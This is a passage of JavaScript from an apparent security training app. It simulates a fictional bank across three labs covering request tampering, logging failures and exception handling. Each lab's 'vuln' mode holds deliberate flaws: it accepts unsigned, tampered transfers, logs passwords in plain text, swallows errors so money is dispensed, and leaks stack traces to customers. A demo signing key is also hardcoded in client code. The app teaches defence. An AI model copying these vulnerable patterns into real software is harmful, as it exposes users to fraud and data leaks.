    var users = KB.freshUsers(), SERVER_KEY = "demo-server-key-ironvault"; // in real life this key never leaves the server
    root.innerHTML = appShell() +
      "<h3>💸 Transfer 50 JOD to Ahmad (1001)</h3>" +
      '<div class="actions"><button class="btn orange" id="a08send">Send transfer request</button></div>' +
      '<div id="a08mitm" class="hidden"><div class="console-title">🕵️ Interception proxy: the request is paused in transit and can be edited</div>' +
      '<textarea id="a08body" rows="7" class="input-ltr" style="font-size:13px"></textarea>' +
      '<div class="actions" style="margin-top:8px"><button class="btn ghost small" id="a08tamper">Tamper as attacker (5000 → Omar)</button><button class="btn red small" id="a08fwd">Forward to server ➜</button></div></div>' +
      '<div id="a08res"></div><div id="a08bal"></div>' + END;
    var res = q(root, "#a08res"), body = q(root, "#a08body"), mitm = q(root, "#a08mitm"), bal = q(root, "#a08bal");
    function canonical(d) { return JSON.stringify({ from: d.from, to: d.to, amount: d.amount, nonce: d.nonce }); }
    function showBal() {
      bal.innerHTML = '<div class="table-scroll" style="margin-top:10px"><table class="data"><tr><th>Account</th><th>Balance</th></tr>' +
        [1002, 1001, 1004].map(function (id) { var u = KB.byId(users, id); return "<tr><td>" + esc(u.name) + ' <span class="muted mono">' + id + '</span></td><td class="mono">' + money(u.balance) + "</td></tr>"; }).join("") + "</table></div>";
    }
    q(root, "#a08send").addEventListener("click", function () {
      res.innerHTML = ""; mitm.classList.remove("hidden");
      var data = { from: 1002, to: 1001, amount: 50, nonce: Math.random().toString(36).slice(2, 10) };
      if (mode === "vuln") { body.value = JSON.stringify({ from: 1002, to: 1001, amount: 50 }, null, 2); return; }
      if (!hasSubtle()) { body.value = JSON.stringify({ data: data, signature: "(Web Crypto unavailable — open over https)" }, null, 2); return; }
      hmacHex(SERVER_KEY, canonical(data)).then(function (sig) { body.value = JSON.stringify({ data: data, signature: sig }, null, 2); });
    });
    q(root, "#a08tamper").addEventListener("click", function () {
      try {
        var o = JSON.parse(body.value);
        if (o.data) { o.data.amount = 5000; o.data.to = 1004; } else { o.amount = 5000; o.to = 1004; }
        body.value = JSON.stringify(o, null, 2);
      } catch (e) { result(res, "info", "That JSON isn't valid."); }
    });
    q(root, "#a08fwd").addEventListener("click", function () {
      var o; try { o = JSON.parse(body.value); } catch (e) { return result(res, "info", "Server: 400 Bad Request (invalid JSON)."); }
      if (mode === "vuln") {
        var to = KB.byId(users, o.to), amt = Number(o.amount);
        if (!to || isNaN(amt)) return result(res, "info", "Server: request not understood.");
        KB.byId(users, o.from).balance -= amt; to.balance += amt; showBal();
        if (to.id !== 1001 || amt !== 50) return result(res, "bad", "🚨 The server executed exactly what it received: <b>" + money(amt) + " to " + esc(to.name) + "</b>, even though Hiba approved only 50 JOD to Ahmad. Nobody checked that the request hadn't been modified.");
        return result(res, "info", "Executed. Now send again and press Tamper as attacker before forwarding.");
      }
      if (!o.data || !o.signature) return result(res, "good", "🛡️ Server: 400 — unsigned requests are rejected.");
      hmacHex(SERVER_KEY, canonical(o.data)).then(function (expected) {
        if (expected !== o.signature) return result(res, "good", "🛡️ The server recomputed the signature and it doesn't match: <code>" + expected.slice(0, 16) + "… ≠ " + String(o.signature).slice(0, 16) + "…</code><br>The request was modified after Hiba confirmed it, so it was rejected and no money moved. The attacker doesn't have the secret key to sign a new one.");
        var to = KB.byId(users, o.data.to); KB.byId(users, 1002).balance -= o.data.amount; to.balance += o.data.amount; showBal();
        result(res, "good", "✅ Signature valid; the transfer was executed exactly as Hiba approved it.");
      });
    });
    showBal();
  };

  /* ---------------- A09 Logging & Alerting Failures ---------------- */
  LABS.A09 = function (root, mode) {
    var timer = null;
    root.innerHTML = appShell("Security team 🛡️") +
      '<div id="a09dash"></div><div class="actions" style="margin-top:10px"><button class="btn red" id="a09go">Run the attack</button></div>' +
      '<div class="console-title">📋 Server log</div><div class="console" id="a09log"></div><div id="a09alerts"></div><div id="a09res"></div>' + END;
    var dash = q(root, "#a09dash"), log = q(root, "#a09log"), alerts = q(root, "#a09alerts"), res = q(root, "#a09res");
    LABS._cleanup = function () { if (timer) clearInterval(timer); };
    function dashboard(state) {
      dash.innerHTML = '<div class="result ' + (state === "ok" ? "good" : state === "alert" ? "bad" : "info") + '" style="margin-top:0">' +
        (state === "ok" ? "✅ Security dashboard: no alerts. All good." : state === "alert" ? "🚨 Security dashboard: active alerts!" : "Security dashboard: quiet") + "</div>";
    }
    dashboard("idle");
    var guesses = ["qwerty", "hiba123", "password", "123456", "hiba2026", "iloveyou"];
    q(root, "#a09go").addEventListener("click", function () {
      if (timer) clearInterval(timer);
      log.textContent = ""; alerts.innerHTML = ""; res.innerHTML = ""; dashboard("idle");
      var steps = [], k, base = new Date(2026, 11, 16, 3, 10, 0);
      function ts(sec) { var d = new Date(base.getTime() + sec * 1000); return d.toISOString().slice(0, 10) + " " + d.toTimeString().slice(0, 8); }
      for (k = 0; k < 30; k++) steps.push({ kind: "fail", t: k * 2, pw: guesses[k % guesses.length] });
      steps.push({ kind: "success", t: 64 });
      steps.push({ kind: "transfer", t: 95 });
      var i = 0;
      timer = setInterval(function () {
        var s = steps[i++];
        if (!s) {
          clearInterval(timer);
          if (mode === "vuln") {
            dashboard("ok");
            result(res, "bad", "🚨 The whole attack went through and the dashboard says \"All good\". The log has no time, IP or outcome for each attempt, it holds passwords in plain text, and nobody reads it or gets alerted. It could be weeks before anyone notices.");
          } else result(res, "good", "🛡️ Every event was logged in a structured way with no secrets, and alert rules stopped the attack while it was happening: the account was locked and the transfer was held for review.");
          return;
        }
        if (mode === "vuln") {
          if (s.kind === "fail" && i % 6 === 1) logLine(log, "", "login hiba " + s.pw);
          if (s.kind === "success") logLine(log, "", "login ok");
          if (s.kind === "transfer") logLine(log, "", "transfer done");
        } else {
          if (s.kind === "fail") logLine(log, "warn", ts(s.t) + " WARN  auth.login_failed user=hiba ip=203.0.113.45 reason=bad_password");
          if (s.kind === "fail" && i === 10) {
            dashboard("alert");
            alerts.innerHTML += '<div class="alert-pop">🚨 10 failed logins on account hiba within 20 seconds from <span class="mono">203.0.113.45</span>. Security team notified; account temporarily locked.</div>';
          }
          if (s.kind === "success") logLine(log, "err", ts(s.t) + " ALERT auth.login_blocked user=hiba ip=198.51.100.23 geo=unusual reason=account_locked");
          if (s.kind === "transfer") {
            logLine(log, "err", ts(s.t) + " ALERT tx.held user=hiba amount=9500.00 JOD to=unknown time=03:11 reason=night+new_payee+high_value");
            alerts.innerHTML += '<div class="alert-pop">🚨 9,500 JOD transfer at 3 a.m. to a new payee. Held for review; the bank called the account owner.</div>';
          }
        }
      }, 60);
    });
  };

  /* ---------------- A10 Mishandling of Exceptional Conditions ---------------- */
  LABS.A10 = function (root, mode) {
    var me = KB.byId(KB.freshUsers(), 1002);
    root.innerHTML = appShell() +
      '<div class="balance-card"><div class="small muted">Hiba\'s balance</div><div class="amount" id="a10bal"></div></div>' +
      '<label style="display:flex;gap:8px;align-items:center;cursor:pointer"><input type="checkbox" id="a10down" style="width:20px;height:20px"> 🔌 Take the balance service offline (simulated outage)</label>' +
      '<label for="a10amt">ATM withdrawal amount</label><input type="text" id="a10amt" class="input-ltr" value="2000" inputmode="decimal">' +
      '<div class="actions" style="margin-top:8px"><button class="btn orange" id="a10go">Withdraw 🏧</button></div><div id="a10res"></div><div id="a10con"></div>' + END;
    var res = q(root, "#a10res"), conBox = q(root, "#a10con");
    function showBal() { q(root, "#a10bal").textContent = money(me.balance); }
    function balanceServiceHas(amount) {
      if (q(root, "#a10down").checked) {
        var e = new Error("BalanceServiceUnavailable: connect ETIMEDOUT 10.0.3.17:5432");
        e.stackText = "BalanceServiceUnavailable: connect ETIMEDOUT 10.0.3.17:5432\n    at PgPool.connect (/srv/ironvault/node_modules/pg-pool/index.js:45:11)\n    at BalanceService.has (/srv/ironvault/services/balance.js:23:19)\n    at AtmController.withdraw (/srv/ironvault/controllers/atm.js:57:31)\n    user=ironvault_app db=bank";
        throw e;
      }
      return me.balance >= amount;
    }
    q(root, "#a10go").addEventListener("click", function () {
      conBox.innerHTML = "";
      var amt = parseFloat(q(root, "#a10amt").value);
      if (!(amt > 0)) return result(res, "info", "Enter a positive amount.");
      if (mode === "vuln") {
        var ok = true, err = null;
        try { ok = balanceServiceHas(amt); } catch (e) { err = e; /* ignored! */ }
        if (!ok) return result(res, "info", "❌ Insufficient funds. (Tick the outage box and try again.)");
        me.balance -= amt; showBal();
        if (err) {
          result(res, "bad", "🚨 The service failed, the code ignored the error and kept its default <code>ok = true</code>. <b>" + money(amt) + " was dispensed</b> and the balance went negative. On top of that, internal error details were shown to the customer:");
          conBox.innerHTML = '<div class="console"><span class="err">' + esc(err.stackText) + "</span></div>";
        } else result(res, "info", "Withdrawal complete.");
        return;
      }
      try {
        if (!balanceServiceHas(amt)) return result(res, "good", "❌ Insufficient funds. Nothing was withdrawn.");
        me.balance -= amt; showBal(); result(res, "good", "✅ Withdrawal complete.");
      } catch (e) {
        var ref = "IVB-" + Math.random().toString(16).slice(2, 6).toUpperCase();
        result(res, "good", "🛡️ Sorry, the service is unavailable right now and no money was withdrawn. Please try again later. Reference: <b class=\"mono\">" + ref + "</b>");
        conBox.innerHTML = '<div class="console-title">🔒 Internal log (never shown to the customer)</div><div class="console"><span class="warn">ERROR ref=' + ref + " " + esc(e.message) + "</span></div>";
      }
    });
    showBal();
  };

  window.LABS = LABS;
})();
